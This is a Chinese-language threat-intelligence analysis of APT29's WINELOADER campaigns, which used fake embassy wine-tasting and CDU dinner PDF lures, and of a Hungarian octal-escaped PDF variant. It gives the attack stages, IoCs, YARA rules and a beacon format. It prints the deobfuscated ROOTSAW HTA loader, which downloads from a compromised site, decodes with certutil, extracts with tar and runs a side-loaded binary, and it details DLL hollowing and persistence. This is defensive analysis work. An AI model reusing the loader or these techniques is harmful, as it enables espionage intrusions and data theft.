# [APT] APT29 Cozy Bear假冒外交品酒会与政党晚宴PDF诱饵投放WINELOADER后门

* **攻击类型**：APT 国家级政治与外交间谍行动（高逼真外交/政党社交活动 PDF 诱饵 + 被控合法站点分阶段投递 + ROOTSAW/HTA 脚本解密 + 合法微软签名程序 DLL 侧载与内存无文件加载 `WINELOADER` 后门）
* **活跃时间与地区**：
  * **外交品酒会链与早期行动**：2024 年 1 月下旬首次观测到 `WINELOADER` 投入实战（针对捷克、德国、印度、意大利、拉脱维亚和秘鲁的外交实体）；2024 年 1 月 29 日制作品酒会诱饵 PDF，2024 年 2 月针对欧洲外交官开展行动（Zscaler 于 2024 年 2 月 27 日披露，本地实样于 2024 年 3 月 2 日捕获）。
  * **德国政党晚宴链**：2024 年 2 月 26 日起针对德国政党（首次扩展至政党目标）投递基督教民主联盟（CDU）主题晚宴诱饵（Mandiant 于 2024 年 3 月 22 日披露）。
  * **关联八进制 URI 钓鱼实样**：`2026-11-05` 捕获（针对匈牙利目标 `HUN`）。
* **涉事软件与样本**：
  * **威胁组织**：俄罗斯对外情报局（SVR）关联组织 **`APT29`**（别名 `Cozy Bear`、`Midnight Blizzard`）；关联八进制 PDF 实样归属 **`UNC4057`**。
  * **诱饵主题与伪装文件**：
    * 印度驻外大使馆 2024 年 2 月 2 日品酒会邀请函暨虚假问卷 PDF：`wine.pdf`（41,311 B，LibreOffice 6.4 生成）、`wine.hta`。
    * 德国基督教民主联盟（CDU）2024 年 3 月 1 日晚宴邀请函：`Invite.pdf`（MD5：`fb6323c19d3399ba94ecd391f7e35a9c`，LibreOffice 6.4 默认用户 `"Writer"` 生成）、`invite.hta`（36,642 B，`<HTA:APPLICATION ID="INVITE" APPLICATIONNAME="Data">`）。
    * 匈牙利语内部联络文档诱饵：`BP_PS_kapcsolata.pdf`（543,825 B，Author `Leah Berry`，Adobe PDF Services / Microsoft Word 2019 创建）。
  * **载荷家族与被滥用合法微软程序**：第一阶段下载器 `ROOTSAW`（又名 `EnvyScout`，使用公开混淆器 `obfuscator.io`）；第二阶段模块化后门 `WINELOADER`（与 APT29 历史家族 `BURNTBATTER`、`MUSKYBEAT`、`BEATDROP` 共享特征）；被滥用于 DLL 侧载的微软官方签名程序 `sqlwriter.exe` 与 `SqlDumper.exe`（MD5：`f32c04ad97fa25752f9488781853f0ea`）；恶意侧载 DLL `vcruntime140.dll`。
  * **被控跳转站点与 C2 基础设施**：
    * 品酒会链跳转站与下载点：`hxxps://seeceafcleaners[.]co[.]uk/wine.php`、`seeceafcleaners[.]co[.]uk/cert.php`；C2 域名 `castechtools.com`（`GET /api.php`）。
    * 德国政党链被控 WordPress 跳转站：`https://waterforvoiceless[.]org/invite.php`、`https://waterforvoiceless[.]org/util.php`；C2 域名 `https://siestakeying[.]com/auth.php`。
    * 匈牙利八进制 PDF 落地页：`hxxps://deducationist[.]com/rejets_6bc7c1/zibethdisowntexter[.]php?Sabo=vsbejyf63fwhrvbhk4u8wy7gerh`。
  * **报告 IoCs（MD5）**：`invite.php` ZIP（`7a465344a58a6c67d5a733a815ef4cb7`）、`invite.hta`（`efafcd00b9157b4146506bd381326f39`）、`invite.txt`（`44ce4b785d1795b71cee9f77db6ffe1b`）、`invite.zip`（`5928907c41368d6e87dc3e4e4be30e42`）、`vcruntime140.dll`（`e017bfc36e387e8c3e7a338782805dde`、`8bd528d2b828c9289d9063eba2dc6aa0`）。
  * **高危系统机制**：HTA 脚本宿主（`mshta.exe`）执行 `Wscript.Shell` 与 `Scripting.FileSystemObject`、系统工具 `certutil -decode` 与 `tar -xf`、DLL 侧载（DLL Side-Loading）、系统随机 DLL 内存镂空（DLL Hollowing）、用户态 `ntdll` Hook 绕过、计划任务 `MS SQL Writer` 与注册表启动项 `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MS SQL Writer`。
  * **关联本地实样与样本总库路径**：
    * `wine.pdf`（SHA-256 `3739b2eae11c8367b576869b68d502b97676fb68d18cc0045f661fbe354afcb9`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(Midnight_Blizzard_WINELOA_3739b2eae11c_3739b2eae11c8367b576869b68d502b97676fb68d18cc0045f661fbe354afcb9.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(Midnight_Blizzard_WINELOA_3739b2eae11c8367.pdf`。
    * `invite.hta`（SHA-256 `a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(RootSaw_WINELOADER)_a0f183ea54cb_a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(RootSaw_WINELOADER)_a0f183ea54cb25dd.hta`。
    * `BP_PS_kapcsolata.pdf`（SHA-256 `6ee17554545ebe2c31f1462e2758e1e16b0b5aacef1274ff6c57345b79eab1e2`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/UNC4057-OctalPDF-Phish_6ee17554545e_6ee17554545ebe2c31f1462e2758e1e16b0b5aacef1274ff6c57345b79eab1e2.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/UNC4057-OctalPDF-Phish_6ee17554545ebe2c.pdf`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高保真社交与政治活动 PDF 诱饵投递（假使馆品酒会 / 政党晚宴）

* **行为序列与强迫交互**：
  1. **案例 A（外交品酒会行动，2024 年 1 月末–2 月）**：APT29 于 2024 年 1 月 29 日 10:38 UTC 使用 LibreOffice 6.4 制作了一份高度逼真的 PDF 邀请函（本地实样 `wine.pdf`），冒充印度驻外大使馆，邀请驻欧外交官出席定于 2024 年 2 月 2 日在印度大使官邸举办的品酒会，并在文档中嵌入「填写参与问卷」的超链接诱导点击。
  2. **案例 B（德国政党晚宴行动，2024 年 2 月 26 日起）**：APT29 首次使用德语编写诱饵内容，向德国政党人士发送带有德国基督教民主联盟（CDU）官方徽标的钓鱼邮件与附件，声称邀请其参加 2024 年 3 月 1 日星期五 18:30 举行的晚宴招待会，文档中同样嵌入活动确认外链。
  3. **案例 C（匈牙利定向 PDF 变体，2026 年 11 月 5 日）**：`UNC4057` 投递 6 页匈牙利语联络文档 `BP_PS_kapcsolata.pdf`，在 `/Annots` 链接中采用八进制转义隐藏带受害者独立追踪令牌（`?Sabo=...`）的外链，诱导收件人点击跳转至 `deducationist[.]com`。
* **真实诱骗原话 / 界面文案**：

> **【本地实样 `invite.hta` 尾部德语晚宴诱饵界面逐字原话】**
> * `"Veranstaltungstermin: Freitag, 1. März, 18:30 Uhr"`（德语直译：「活动时间：3 月 1 日星期五 18:30」）
> * `"Kleiderordnung: Business-Smart"`（德语直译：「着装要求：商务休闲正装」）
>
> **【原文转述话术（品酒会与政党晚宴 PDF 诱饵主题）】**
> * 英文 PDF 诱饵以印度大使口吻诚邀外交官于 2024 年 2 月 2 日赴大使官邸参加品酒活动，并引导点击文档内的调查问卷链接以确认出席或填写偏好。
> * 德文 CDU 诱饵附带基督教民主联盟（CDU）标识，邀请收件人参加 3 月 1 日举办的晚宴招待会，并明确标注具体入场时间与商务着装规范以消除政界人士戒心。

---

#### 阶段 2：被控合法站点跳转下载 ZIP 与伪装文档同步展示

* **行为序列与强迫交互**：
  1. 当外交官点击 `wine.pdf` 中的超链接（实测 PDF 内包含 3 处 `/Annot /Subtype /Link` `/URI` 注解）时，浏览器跳转至被攻击者事先攻陷的英国保洁公司合法网站 `hxxps://seeceafcleaners[.]co[.]uk/wine.php`，该页面自动下发包含恶意 HTML 应用文件 `wine.hta` 的 ZIP 压缩包。
  2. 在德国政党行动中，点击德语诱饵文档内的钓鱼链接会跳转至被攻陷的合法 WordPress 站点 `https://waterforvoiceless[.]org/invite.php`，下载包含 `ROOTSAW` 第一阶段载荷 `invite.hta` 的恶意 ZIP 归档。
  3. 受害者双击解压并运行压缩包内的 `wine.hta` 或 `invite.hta` 后，`mshta.exe` 会在前台窗口渲染与原 PDF 内容高度一致的诱饵页面（如继续展示 2024 年 2 月品酒会详情或 CDU 德语晚宴着装通知，或弹出第二阶段 CDU 主题诱饵文档 `Invite.pdf`），以此麻痹受害者使其认为只是正常的活动回执页面。
* **真实诱骗原话 / 界面文案**：
* **真实诱骗原话 / 界面文案**：前台继续复现阶段 1 的品酒会或 CDU 晚宴通知文案（如 `invite.hta` 中展示 `"Veranstaltungstermin: Freitag, 1. März, 18:30 Uhr"` 与 `"Kleiderordnung: Business-Smart"`），同时在后台静默执行混淆脚本。

---

#### 阶段 3：HTA 混淆脚本落盘解码、tar 解压与微软签名程序 DLL 侧载

* **行为序列与强迫交互**：
  1. `wine.hta` / `invite.hta` 内部嵌入经 `obfuscator.io` 与十六进制字符串数组混淆的 JavaScript 代码，在后台通过 `XMLHttpRequest` 向同源被控站点发起 `GET` 请求拉取 Base64 编码的文本载荷：
     * 品酒会链请求 `seeceafcleaners[.]co[.]uk/cert.php`，保存为 `C:\Windows\Tasks\text.txt`；
     * 德国政党链调用 `Ijdaskjw("https://waterforvoiceless.org/util.php")`，通过 `Scripting.FileSystemObject` 写入 `C:\Windows\Tasks\invite.txt`。
  2. 随后脚本调用 `Wscript.Shell` 隐藏窗口（`0x0`）依次执行两条系统内置命令：
     * 先运行 `certutil -decode` 将伪装文本还原为 ZIP 压缩包（`text.zip` 或 `invite.zip`）；
     * 间隔约 3 秒后运行 Windows 原生 `tar -xf ... -C C:\Windows\Tasks\` 解压出两个文件（本地 `invite.hta` 实样亦解码出 `\Sql` 目标路径与 `tar -xf` 参数）。
  3. 解压产物中故意搭配一个拥有微软官方数字签名的合法可执行文件与一个恶意构造的同名运行库 DLL：
     * 品酒会链使用合法微软文件 `sqlwriter.exe` + 恶意 `vcruntime140.dll`；
     * 德国政党链使用合法微软调试转储工具 `SqlDumper.exe` + 恶意 `vcruntime140.dll`。
  4. 脚本执行 `C:\Windows\Tasks\sqlwriter.exe`（或 `SqlDumper.exe`），合法进程启动时按当前目录优先规则自动侧载（DLL Side-Loading）恶意 `vcruntime140.dll`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的界面提示（脚本在后台静默运行 `0x0` 隐藏窗口）。

---

#### 阶段 4：RC4 内存解密、DLL 镂空隐身与长效驻留窃密

* **行为序列与强迫交互**：
  1. 恶意 `vcruntime140.dll` 导出函数 `_set_se_translator_`（或对应入口）启动后，首先校验宿主进程/DLL 名称并绕过 `ntdll` 用户态 Hook，随后使用硬编码的 256 字节 RC4 密钥解密内嵌的 `WINELOADER` 核心模块（编译为位置无关 Shellcode，内含 C2 配置、RC4 密钥与 70 条加密字符串）。
  2. 为规避静态扫描与敏感字符串检测，`WINELOADER` 仅在使用瞬间解密字符串并随即重新加密，同时在使用后清零存储 API 结果和明文的内存缓冲区。
  3. 解密后的核心模块采用 **DLL 镂空（DLL Hollowing）** 技术，从 Windows 系统目录随机挑选一个系统 DLL 将自身注入（显式避开 `advapi32.dll`、`api-ms-win-crt-math-l1-1-0.dll`、`api-ms-win-crt-stdio-l1-1-0.dll`、`bcryptprimitives.dll`、`iphlpapi.dll`、`kernel32.dll`、`kernelbase.dll`、`mscoree.dll`、`ntdll.dll`、`ole32.dll`、`rpcrt4.dll`、`shlwapi.dll`、`user32.dll`、`wininet.dll` 等 14 个核心依赖库），并在发出首个 C2 心跳前再次随机注入另一系统 DLL 变换驻留载体。
  4. `WINELOADER` 伪装 Firefox 86.1 的 User-Agent，向 C2（`castechtools.com/api.php` 或 `https://siestakeying[.]com/auth.php`）发送罕见**携带 RC4 加密二进制请求体的 `HTTP GET` 心跳包**（前置 `ProcessPrng` 生成的随机填充字节使长度不少于 1,381 字节，汇报本机 IP、父进程名/PID/令牌提权类型、用户名、主机名及模块 ID）。
  5. 根据 C2 下发的指令，`WINELOADER` 可在进程内同步/异步加载新模块、注入其他 DLL、修改休眠轮询间隔（默认 2 秒或 120,000 毫秒），或部署持久化模块：将 `sqlwriter.exe` 与 `vcruntime.dll` 复制到 `C:\Windows\Tasks` 并创建名为 `MS SQL Writer`（描述 `SQL Server VSS Writer 64-bit`）的每日计划任务，或写入注册表启动项 `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\MS SQL Writer`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（属后台隐蔽驻留与 C2 通信阶段）。

---

### 真实样本静态逆向与代码对抗特征

1. **Mandiant 解混淆后的 `ROOTSAW`（`invite.hta`）核心投递脚本**
```javascript
var a = new ActiveXObject("Wscript.Shell");
function Ijdaskjw(_0x559297) {
  var _0x3bd487 = new XMLHttpRequest();
  _0x3bd487.onreadystatechange = function () {
    if (_0x3bd487.readyState == 0x4 && _0x3bd487.status == 0xc8) {
      var _0x11aa10 = _0x3bd487.response;
      var _0xce698d = new ActiveXObject("Scripting.FileSystemObject");
      var _0x20081c = _0xce698d.OpenTextFile("C:\\Windows\\Tasks\\invite.txt", 0x2, true, 0x0);
      _0x20081c.Write(_0x11aa10);
      _0x20081c.close();
      a.Run("certutil -decode C:\\Windows\\Tasks\\invite.txt C:\\Windows\\Tasks\\invite.zip", 0x0);
      var _0x245d53 = Date.now();
      var _0x3f9f72 = null;
      do {
        _0x3f9f72 = Date.now();
      } while (_0x3f9f72 - _0x245d53 < 0xbb8);
      a.Run("tar -xf C:\\Windows\\Tasks\\invite.zip -C C:\\Windows\\Tasks\\ ", 0x0);
      var _0x245d53 = Date.now();
      var _0x3f9f72 = null;
      do {
        _0x3f9f72 = Date.now();
      } while (_0x3f9f72 - _0x245d53 < 0xdac);
      a.Run("C:\\Windows\\Tasks\\SqlDumper.exe", 0x0);
    }
  };
  _0x3bd487.open("GET", _0x559297, true);
  _0x3bd487.send(null);
}
Ijdaskjw("https://waterforvoiceless.org/util.php");
```

2. **`WINELOADER` 异常 HTTP GET 带加密请求体信标协议格式**
```http
GET /api.php HTTP/1.1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:86.1) Gecko/20100101 Firefox/86.1
Host: castechtools.com
Content-Length: 54674

[54,674 bytes of 256-byte RC4 encrypted payload:
 2B PaddingLen(n) + nB ProcessPrng Padding + 8B CampaignID(5F D5 97 93 ED 26 CB 5A) +
 8B SessionID + 8B LocalIP + 512B ParentProcess(Unicode) + 512B UserName(Unicode) +
 30B MachineName(Unicode) + 4B ParentPID + 1B TokenElevation + 8B PollInterval +
 1B ReqType + 8B MsgLen + 8B Unknown + 8B ModuleID]
```

3. **Mandiant 披露的 `ROOTSAW` 与 `WINELOADER` 核心 YARA 特征规则**
```yara
rule M_APT_Dropper_Rootsaw_Obfuscated
{
    strings:
        $ = "function _"
        $ = "new XMLHttpRequest();"
        $ = "'\\x2e\\x7a\\x69\\x70'"
        $ = "'\\x4f\\x70\\x65\\x6e'"
        $ = "\\x43\\x3a\\x5c\\x57"
    condition:
        all of them
}

rule M_APT_Downloader_WINELOADER_1
{
    strings:
        $ = {B9 00 01 00 00 99 F7 F9 8B 44 24 [50-200] 0F B6 00 3D FF 00 00 00}
        $ = {0F B6 00 3D FF 00 00 00}
    condition:
        all of them
}

rule M_APT_Downloader_WINELOADER_2
{
    strings:
        $ = {48 8D 0D ?? ?? 00 00 48 C7 C2 ?? ?? 00 00 E8 [4] 48 8d 0D [4] 48 8D 05 [4] 48 89 05 }
    condition:
        all of them
}
```

4. **本地已下载实样静态逆向特征核验**
   * **`wine.pdf`（`3739b2eae11c8367b576869b68d502b97676fb68d18cc0045f661fbe354afcb9`，41,311 B）**：PDF 1.5 格式，字节流中存在 3 处 `/Annot /Subtype /Link` 链接注解，其 `/URI` 均明确指向 `hxxps://seeceafcleaners[.]co[.]uk/wine[.]php`。
   * **`invite.hta`（`a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c`，36,642 B）**：以 `<!DOCTYP` 开头（魔数 `3c21444f43545950`），包含 `<HTA:APPLICATION ID="INVITE" APPLICATIONNAME="Data">`；头部 `_0x166b8d` 十六进制转义数组可还原 `tar `（`\x74\x61\x72\x20`）、`-xf `（`\x2d\x78\x66\x20`）、` -de`（`\x20\x2d\x64\x65`）、`\Sql`（`\x5c\x53\x71\x6c`）与 ` C:\`（`\x20\x43\x3a\x5c`），尾部嵌有完整的德语晚宴 HTML 诱饵。
   * **`BP_PS_kapcsolata.pdf`（`6ee17554545ebe2c31f1462e2758e1e16b0b5aacef1274ff6c57345b79eab1e2`，543,825 B）**：6 页文档，元数据显示由 Adobe PDF Services 生成、Microsoft Word 2019 创建（Author `Leah Berry`）；`/Annots /URI` 字段全部采用八进制转义逃避正则匹配，如 `https\072\057\057deducationist\056com\057rejets\1376bc7c1\057zibethdisowntexter\056php\077Sabo\075vsbejyf63fwhrvbhk4u8wy7gerh`（将 `:` `/` `.` `_` `?` `=` 分别编码为 `\072` `\057` `\056` `\137` `\077` `\075`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Zscaler: European Diplomats Targeted by APT29 WINELOADER](https://www.zscaler.com/jp/blogs/security-research/european-diplomats-targeted-apt29-cozy-bear-wineloader)
  * [Mandiant: APT29 WINELOADER Targeting German Political Parties](https://cloud.google.com/blog/topics/threat-intelligence/apt29-wineloader-german-political-parties)
* **真实下载样本**：
  * `APT29 (Midnight Blizzard / WINELOADER)` `wine.pdf`（来源池：`live_malwarebazaar` · 首次捕获：`2024-03-02`）
    * 完整 SHA-256：`3739b2eae11c8367b576869b68d502b97676fb68d18cc0045f661fbe354afcb9`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(Midnight_Blizzard_WINELOA_3739b2eae11c_3739b2eae11c8367b576869b68d502b97676fb68d18cc0045f661fbe354afcb9.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(Midnight_Blizzard_WINELOA_3739b2eae11c8367.pdf`
  * `APT29 (RootSaw / WINELOADER)` `invite.hta`（来源池：`live_malwarebazaar` · 首次捕获：`2024-03-22`）
    * 完整 SHA-256：`a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT29_(RootSaw_WINELOADER)_a0f183ea54cb_a0f183ea54cb25dd8bdba586935a258f0ecd3cba0d94657985bb1ea02af8d42c.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT29_(RootSaw_WINELOADER)_a0f183ea54cb25dd.hta`
  * `UNC4057` `BP_PS_kapcsolata.pdf`（来源池：`live_malwarebazaar` · 首次捕获：`2026-11-05`）
    * 完整 SHA-256：`6ee17554545ebe2c31f1462e2758e1e16b0b5aacef1274ff6c57345b79eab1e2`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/raw_archives/UNC4057-OctalPDF-Phish_6ee17554545e_6ee17554545ebe2c31f1462e2758e1e16b0b5aacef1274ff6c57345b79eab1e2.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Cross-Platform/malicious_samples/payloads/UNC4057-OctalPDF-Phish_6ee17554545ebe2c.pdf`
